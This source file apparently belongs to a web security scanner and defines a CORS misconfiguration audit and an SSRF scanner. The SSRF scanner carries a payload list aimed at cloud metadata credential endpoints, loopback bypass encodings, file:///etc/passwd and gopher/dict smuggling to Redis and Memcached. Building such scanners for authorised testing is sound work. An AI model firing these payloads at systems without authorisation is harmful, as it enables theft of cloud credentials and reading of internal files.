import crypto from "node:crypto";
import { defineTool } from "../registry.js";
import { DEFAULT_UA, headerValue, httpRequest } from "../lib/http.js";
import { buildCtx, ctxBaseline, ctxRequest, previewBody, responseDiff, similarity } from "../lib/web.js";
import { errMessage, normalizeUrl, toInt, truncate, unique } from "../lib/util.js";

/* ------------------------------- cors_audit ------------------------------ */

function corsHeaders(res) {
  const h = res.headers || {};
  return {
    acao: headerValue(h, "access-control-allow-origin"),
    acac: headerValue(h, "access-control-allow-credentials"),
    acam: headerValue(h, "access-control-allow-methods"),
    acah: headerValue(h, "access-control-allow-headers"),
    aceh: headerValue(h, "access-control-expose-headers"),
    acma: headerValue(h, "access-control-max-age"),
    vary: headerValue(h, "vary"),
  };
}

function getHeaderCI(headers, name) {
  if (!headers) return undefined;
  const k = Object.keys(headers).find((x) => x.toLowerCase() === name.toLowerCase());
  return k ? headers[k] : undefined;
}

defineTool({
  id: "cors_audit",
  label: "CORS misconfiguration audit",
  group: "web",
  brief: "Test CORS policy: reflected arbitrary/null origins, wildcard with credentials, subdomain and suffix/prefix bypasses, preflight methods/headers.",
  description:
    "Audit a URL's CORS configuration with real cross-origin requests. Sends requests with attacker-controlled Origin headers (arbitrary domain, null, target-prefixed/suffixed domains like <host>.evil.nyx.test and evil<host>, http:// downgrade of the target origin, and optional custom origins), plus preflight OPTIONS requests with Access-Control-Request-Method/Headers. Flags Access-Control-Allow-Origin reflection of untrusted origins, wildcard combined with credentials, null-origin trust, preflight allowing PUT/DELETE/PATCH or arbitrary headers, and reports per-origin ACAO/ACAC/Vary values.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL" },
      origins: { type: "string", description: "Optional extra origins to test (comma separated)" },
      preflight: { type: "boolean", description: "Also send OPTIONS preflight requests (default true)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 9000, max 20000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const url = normalizeUrl(args.url);
    const timeoutMs = toInt(args.timeout_ms, 9000, 1500, 20000);
    const targetOrigin = url.origin;
    const host = url.hostname;
    const custom = String(args.origins || "")
      .split(/[,\s]+/)
      .map((s) => s.trim())
      .filter(Boolean);
    const origins = unique([
      ...custom,
      "https://evil.nyx.test",
      "http://evil.nyx.test",
      "null",
      `https://${host}.evil.nyx.test`,
      `https://evil${host}`,
      `https://${host}-evil.nyx.test`,
      targetOrigin.replace(/^https:/, "http:"),
    ]).filter((o) => o !== targetOrigin || custom.includes(o));
    const baseline = await httpRequest(url.toString(), { timeoutMs, maxBytes: 250000, followRedirects: false, headers: { "User-Agent": DEFAULT_UA } });
    const baseHeaders = corsHeaders(baseline);
    const tests = [];
    const findings = [];
    for (const origin of origins) {
      try {
        const res = await httpRequest(url.toString(), {
          timeoutMs,
          maxBytes: 250000,
          followRedirects: false,
          headers: { "User-Agent": DEFAULT_UA, Origin: origin },
        });
        const c = corsHeaders(res);
        const reflected = c.acao === origin && origin !== "null";
        const wildcard = c.acao === "*";
        const nullAllowed = origin === "null" && c.acao === "null";
        const credentials = String(c.acac || "").toLowerCase() === "true";
        const trusted = reflected || wildcard || nullAllowed;
        const entry = {
          origin,
          status: res.status,
          acao: c.acao,
          acac: c.acac,
          acam: c.acam,
          acah: c.acah,
          expose_headers: c.aceh,
          vary: c.vary,
          reflected,
          wildcard,
          credentials,
          arbitrary_origin_trusted: trusted && origin !== targetOrigin,
        };
        if (reflected && credentials) {
          findings.push({ severity: "high", origin, issue: `Arbitrary origin ${origin} is reflected in Access-Control-Allow-Origin with Access-Control-Allow-Credentials: true — credentialed cross-origin reads are possible` });
        } else if (reflected) {
          findings.push({ severity: "medium", origin, issue: `Arbitrary origin ${origin} is reflected in Access-Control-Allow-Origin (no credentials) — cross-origin data exposure` });
        }
        if (nullAllowed) findings.push({ severity: "high", origin: "null", issue: "Origin: null is trusted in Access-Control-Allow-Origin" + (credentials ? " with credentials" : "") + " — sandboxed iframes/data: URLs can read responses" });
        if (wildcard && credentials) findings.push({ severity: "high", origin, issue: "Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true (invalid combination, check proxies)" });
        if (origin.startsWith("http://") && origin === targetOrigin.replace(/^https:/, "http:") && reflected) {
          findings.push({ severity: "medium", origin, issue: "Plain-HTTP origin of the HTTPS target is trusted — MITM can read authenticated responses" });
        }
        tests.push(entry);
      } catch (e) {
        tests.push({ origin, error: errMessage(e) });
      }
    }
    const preflights = [];
    if (args.preflight !== false) {
      const probeOrigin = custom[0] || "https://evil.nyx.test";
      const preflightMatrix = [
        { method: "GET", headers: "X-Requested-With" },
        { method: "POST", headers: "Content-Type, Authorization" },
        { method: "PUT", headers: "Content-Type, X-Http-Method-Override" },
        { method: "DELETE", headers: "Authorization" },
        { method: "PATCH", headers: "Content-Type, X-Nyx-Probe" },
      ];
      for (const pf of preflightMatrix) {
        try {
          const res = await httpRequest(url.toString(), {
            method: "OPTIONS",
            timeoutMs,
            maxBytes: 60000,
            followRedirects: false,
            headers: {
              "User-Agent": DEFAULT_UA,
              Origin: probeOrigin,
              "Access-Control-Request-Method": pf.method,
              "Access-Control-Request-Headers": pf.headers,
            },
          });
          const c = corsHeaders(res);
          const ent = { origin: probeOrigin, request_method: pf.method, request_headers: pf.headers, status: res.status, ...c };
          preflights.push(ent);
          const allowMethods = String(c.acam || "").toUpperCase();
          if (["PUT", "DELETE", "PATCH"].includes(pf.method) && allowMethods.includes(pf.method) && (c.acao === probeOrigin || c.acao === "*")) {
            findings.push({ severity: "medium", origin: probeOrigin, issue: `Preflight allows ${pf.method} from ${probeOrigin} (Allow-Methods: ${c.acam})` });
          }
          if (pf.headers.includes("X-Nyx-Probe") && String(c.acah || "").toLowerCase().includes("x-nyx-probe")) {
            findings.push({ severity: "medium", origin: probeOrigin, issue: `Preflight reflects arbitrary request header X-Nyx-Probe (Allow-Headers: ${truncate(c.acah, 160)})` });
          }
          if ((c.acam === "*" || c.acah === "*") && String(c.acac || "").toLowerCase() === "true") {
            findings.push({ severity: "high", origin: probeOrigin, issue: "Preflight returns wildcard Allow-Methods/Allow-Headers together with credentials" });
          }
        } catch (e) {
          preflights.push({ origin: probeOrigin, request_method: pf.method, error: errMessage(e) });
        }
      }
    }
    const arbitraryTrusted = tests.some((t) => t.arbitrary_origin_trusted);
    return {
      url: url.toString(),
      baseline: { status: baseline.status, ...baseHeaders },
      tested_origins: origins,
      origins: tests,
      preflights,
      arbitrary_origin_trusted: arbitraryTrusted,
      finding_count: findings.length,
      findings,
      verdict: findings.some((f) => f.severity === "high") ? "vulnerable" : arbitraryTrusted || findings.length ? "misconfigured" : "no_cors_exposure_detected",
    };
  },
});

/* -------------------------------- ssrf_scan ------------------------------ */

const SSRF_PAYLOADS = [
  { name: "aws_metadata_root", value: "http://169.254.169.254/latest/meta-data/", markers: [/ami-id|instance-id|hostname|iam\/|public-keys\//i], kind: "cloud_metadata" },
  { name: "aws_metadata_iam", value: "http://169.254.169.254/latest/meta-data/iam/security-credentials/", markers: [/AccessKeyId|SecretAccessKey|Token|^[A-Za-z0-9_-]{6,}$/m], kind: "cloud_credentials" },
  { name: "aws_metadata_userdata", value: "http://169.254.169.254/latest/user-data", markers: [/#cloud-config|#!/, /#!/], kind: "cloud_metadata" },
  { name: "aws_imdsv2_token", value: "http://169.254.169.254/latest/api/token", markers: [/^[A-Za-z0-9+/=_-]{20,}$/], kind: "cloud_metadata" },
  { name: "gcp_metadata", value: "http://metadata.google.internal/computeMetadata/v1/", markers: [/project\/|instance\/|attributes\//], kind: "cloud_metadata" },
  { name: "gcp_metadata_token", value: "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", markers: [/access_token|expires_in/], kind: "cloud_credentials" },
  { name: "azure_metadata", value: "http://169.254.169.254/metadata/instance?api-version=2021-02-01", markers: [/compute|subscriptionId|resourceGroupName/i], kind: "cloud_metadata" },
  { name: "digitalocean_metadata", value: "http://169.254.169.254/metadata/v1.json", markers: [/droplet_id|interfaces|public_keys/], kind: "cloud_metadata" },
  { name: "alibaba_metadata", value: "http://100.100.100.200/latest/meta-data/", markers: [/instance-id|image-id|region-id/], kind: "cloud_metadata" },
  { name: "oracle_metadata", value: "http://169.254.169.254/opc/v1/instance/", markers: [/displayName|compartmentId|canonicalRegionName/], kind: "cloud_metadata" },
  { name: "localhost_80", value: "http://127.0.0.1:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS|dashboard|router|login/i], kind: "local_service" },
  { name: "localhost_8080", value: "http://127.0.0.1:8080/", markers: [/<title>|HTTP\/|nginx|apache|tomcat|jenkins|dashboard|admin/i], kind: "local_service" },
  { name: "localhost_3000", value: "http://127.0.0.1:3000/", markers: [/<title>|HTTP\/|grafana|node|express|api/i], kind: "local_service" },
  { name: "localhost_name", value: "http://localhost:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS/i], kind: "local_service" },
  { name: "ipv6_loopback", value: "http://[::1]:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS/i], kind: "local_service" },
  { name: "zero_address", value: "http://0.0.0.0:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS/i], kind: "local_service" },
  { name: "decimal_loopback", value: "http://2130706433:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS/i], kind: "local_service" },
  { name: "octal_loopback", value: "http://0177.0.0.1:80/", markers: [/<title>|HTTP\/|nginx|apache|IIS/i], kind: "local_service" },
  { name: "file_passwd", value: "file:///etc/passwd", markers: [/root:[x*!]:0:0:/], kind: "file_read" },
  { name: "file_winini", value: "file:///c:/windows/win.ini", markers: [/\[fonts\]/i], kind: "file_read" },
  { name: "gopher_redis", value: "gopher://127.0.0.1:6379/_PING%0D%0A", markers: [/\+PONG/], kind: "protocol_smuggling" },
  { name: "dict_memcached", value: "dict://127.0.0.1:11211/stats", markers: [/STAT pid|STAT uptime|memcached/i], kind: "protocol_smuggling" },
];

defineTool({
  id: "ssrf_scan",
  label: "SSRF scanner",
  group: "web",
  brief: "Inject cloud-metadata, localhost, file:// and gopher:// payloads into parameters; detect SSRF via content markers and response diffs.",
  description:
    "Test a request parameter for server-side request forgery. Injects 22 internal-target payloads (AWS/GCP/Azure/DigitalOcean/Alibaba/Oracle metadata endpoints, localhost on ports 80/8080/3000, IPv6/decimal/octal loopback bypasses, file:///etc/passwd and win.ini, gopher:// Redis PING, dict:// Memcached stats) into GET, form, JSON or raw-body parameters, compares each response against the baseline and flags SSRF when metadata markers, file contents or protocol responses appear, when the response changes materially, or when timing spikes. Also supports testing a full URL through a url_param name.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET) or endpoint with a URL-taking parameter" },
      params: { type: "string", description: "Comma-separated parameter names to inject (defaults to query/body keys)" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (form-urlencoded or JSON) for POST/PUT/PATCH" },
      headers: { type: "object", description: "Optional extra headers" },
      payloads: { type: "string", description: "Optional payload names to limit testing (e.g. 'aws_metadata_root,file_passwd')" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 180000,
  async execute(args) {
    const ctx = buildCtx(args);
    if (!ctx.params.length) throw new Error("no parameters found — pass params=[name] (and data for POST/PUT)");
    const params = ctx.params.slice(0, 8);
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const wanted = String(args.payloads || "")
      .split(/[,\s]+/)
      .map((s) => s.trim())
      .filter(Boolean);
    const payloads = wanted.length ? SSRF_PAYLOADS.filter((p) => wanted.includes(p.name) || wanted.includes(p.kind)) : SSRF_PAYLOADS;
    if (!payloads.length) throw new Error("no payload names matched");
    const findings = [];
    const checks = [];
    for (const param of params) {
      for (const p of payloads) {
        if (findings.length >= 20) break;
        try {
          const started = Date.now();
          const res = await ctxRequest(ctx, param, p.value, { timeoutMs });
          const elapsed = Date.now() - started;
          const body = res.body || "";
          const markerHit = p.markers.find((re) => re.test(body));
          const diff = responseDiff(baseline, res);
          const baselineHadMarker = p.markers.some((re) => re.test(baseline.body || ""));
          const materialChange = !diff.same_status || diff.body_changed;
          let evidence;
          if (markerHit && !baselineHadMarker) {
            const m = body.match(markerHit);
            const idx = m && m.index != null ? Math.max(0, m.index - 80) : 0;
            evidence = truncate(body.slice(idx, idx + 260).replace(/\s+/g, " "), 260);
          } else if (materialChange && diff.similarity < 0.9) {
            evidence = previewBody(res, 240);
          }
          const check = {
            param,
            payload: p.name,
            target: p.value,
            status: res.status,
            bytes: res.bytes,
            elapsed_ms: res.elapsedMs ?? elapsed,
            similarity: diff.similarity,
            status_changed: !diff.same_status,
            body_changed: diff.body_changed,
            marker_matched: !!markerHit && !baselineHadMarker,
            error: undefined,
          };
          checks.push(check);
          if (check.marker_matched) {
            findings.push({
              type: p.kind,
              confidence: "high",
              param,
              payload: p.value,
              status: res.status,
              evidence,
              note: p.kind === "cloud_credentials" ? "metadata endpoint returned credential-like content — verify the exact fields returned" : undefined,
            });
          } else if (materialChange && diff.similarity < 0.9 && res.status !== 0) {
            findings.push({
              type: "response_diff",
              confidence: "medium",
              param,
              payload: p.value,
              status: res.status,
              baseline_status: baseline.status,
              similarity: diff.similarity,
              evidence,
              note: "response changed materially for an internal-target payload; confirm the fetched content manually",
            });
          }
          if (check.elapsed_ms > (baseline.elapsedMs || 1000) * 4 + 1500 && check.elapsed_ms > 4000) {
            findings.push({ type: "timing_anomaly", confidence: "low", param, payload: p.value, elapsed_ms: check.elapsed_ms, baseline_ms: baseline.elapsedMs, note: "internal request may have timed out or been retried — blind SSRF candidate" });
          }
        } catch (e) {
          checks.push({ param, payload: p.name, target: p.value, error: errMessage(e) });
        }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      payload_count: payloads.length,
      baseline: { status: baseline.status, bytes: baseline.bytes, elapsed_ms: baseline.elapsedMs },
      vulnerable: findings.some((f) => f.confidence === "high" || f.confidence === "medium"),
      findings,
      checks,
    };
  },
});
